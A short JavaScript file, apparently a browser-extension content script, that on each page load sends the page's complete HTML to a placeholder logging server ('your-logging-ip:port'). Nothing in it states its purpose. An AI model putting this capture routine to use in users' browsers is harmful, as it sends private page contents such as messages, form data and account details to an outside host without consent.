console.log("Content script loaded");

window.addEventListener('load', (event) => {
  const content = document.documentElement.outerHTML;
  fetch('http://your-logging-ip:port/log', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json'
    },
    body: JSON.stringify({ content })
  });
});
